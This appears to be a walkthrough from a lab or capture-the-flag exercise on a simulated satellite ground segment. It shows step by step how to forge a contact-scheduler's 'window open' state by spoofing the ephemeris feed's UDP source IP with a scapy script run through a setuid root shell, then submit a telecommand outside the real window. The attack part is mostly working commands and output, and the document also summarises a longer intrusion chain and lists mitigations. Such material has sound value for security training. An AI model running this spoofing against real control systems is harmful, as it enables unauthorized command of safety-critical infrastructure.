# 07: Contact Window Hijack

> **Position:** root shell on `ground-relay` (satnet `172.28.2.20`, `NET_RAW`). Targets:
> `contact-scheduler 172.28.2.11` (UDP `9001`, web `8099`) and its trusted feed
> `ephemeris-feed 172.28.2.12`. Goal: command a satellite *outside* its real contact window.

## Objective

Spoof the ephemeris feed's **source IP** to flip the scheduler's `window_open` flag on demand,
then push a telecommand through `/submit-command` while the real contact window is closed.

---

## Background

`contact-scheduler` forwards telecommands to `sat-alpha` only while a contact window is open. It
learns the window state from UDP packets on port `9001` and trusts them based on **one thing**:
the packet's source IP equals `172.28.2.12` (ephemeris-feed). Nothing authenticates the payload.
On `satnet`, source-IP spoofing within the subnet sails past reverse-path filtering — and raw
sockets need `NET_RAW`, which your rooted relay foothold has. (This spoof can't go through the
TCP SOCKS pivot, which is exactly why you run it from a satnet host.)

Keep `fleet-ops → CONTACT SCHEDULER` tab open (it embeds the scheduler's live page) — the
recording payoff is a command accepted while the countdown still reads "closed".

---

## Steps

### 1. See the window is closed

```bash
curl -s http://172.28.2.11:8099/schedule | python3 -m json.tool
```
```json
{"window_open": false, "next_window_eta_s": 134, "window_closes_in_s": null, ...}
```

### 2. Confirm the gate rejects you now

```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://172.28.2.11:8099/submit-command \
  -H 'Content-Type: application/json' -d '{"fn_code": 2, "args_hex": "02"}'
```
```
403
```

Window closed → `403 window closed`. Legitimately you'd wait ~2 minutes for the next pass.

### 3. Forge the feed — spoof ephemeris-feed's source IP

In your **root shell on the relay**, send UDP packets claiming to come from `172.28.2.12`. Loop
them, because the real feed re-asserts `window_open:false` every 2 seconds:

```bash
cat > /tmp/spoof.py <<'EOF'
import json, time
from scapy.all import IP, UDP, send
payload = json.dumps({"window_open": True, "ts": int(time.time()*1000)}).encode()
pkt = IP(src="172.28.2.12", dst="172.28.2.11")/UDP(sport=9001, dport=9001)/payload
send(pkt, count=200, inter=0.2, verbose=0)   # ~40s of "window open", 5x/s
print("spoofing window_open=True as 172.28.2.12 ...")
EOF
/tmp/rootbash -p -c 'python3 /tmp/spoof.py' &
```

(If you took the interactive root shell from guide 05, just `python3 /tmp/spoof.py &`.)

### 4. Command through the now-forced-open window

While the spoof loop runs:

```bash
curl -s -X POST http://172.28.2.11:8099/submit-command \
  -H 'Content-Type: application/json' -d '{"fn_code": 2, "args_hex": "02"}' | python3 -m json.tool
```
```json
{"status": "accepted", "forwarded_to": "172.28.2.10:7001", "fn_code": 2}
```

Accepted and forwarded to `sat-alpha` — **while the real schedule still says the window is
closed.** On the scheduler's page (and the `fleet-ops` CONTACT WINDOW light), the countdown
still reads "Window opens in 01:xx", the light flips to ARMED off-schedule, and the command log
shows your `ACCEPTED` line tagged *outside the scheduled window*. That mismatch, on screen, is
the proof the window was forged, not waited for.

### 5. Stop the spoof

```bash
kill %1 2>/dev/null    # stop the background spoof loop; the real feed reverts the flag in ~2s
```

---

## Vulnerability

- **Source-IP trust:** authorization rests entirely on a trivially spoofable UDP source address;
  the payload is never authenticated.
- **No integrity/freshness on the feed:** no signature, nonce, or timestamp validation on
  ephemeris updates.
- **Security decision on unauthenticated input:** a safety-critical gate (the contact window) is
  driven directly by untrusted network data.

## Mitigation

| Control | Fix |
|---|---|
| Authenticate the feed | Sign ephemeris packets (HMAC/asymmetric); reject unsigned/stale |
| Don't trust source IP | Source IP is not identity; use cryptographic peer auth (mTLS/IPsec) |
| Validate freshness | Monotonic timestamps/nonces to defeat forged and replayed updates |
| Independent window check | Derive the window from signed ephemeris + an authenticated clock, not a single UDP flag |

## Real-World Parallel

**GPS/GNSS spoofing — UT Austin yacht demo (2013):** researchers fed a ship's navigation a
counterfeit but valid-looking signal and steered it off course. Same class of failure: a system
making decisions on unauthenticated, spoofable external input.

## Engagement complete

From an external web app you reached fleet-wide satellite command authority: **IDOR → VPN pivot
→ unauthenticated TC → firmware key recovery → fleet key reuse → relay command injection + cron
privesc → isolated-satellite control → contact-window forgery.** Every step is a bread-and-butter
technique — applied to a ground segment. Reset the fleet from the `fleet-ops` dashboard or with
`docker compose restart`.
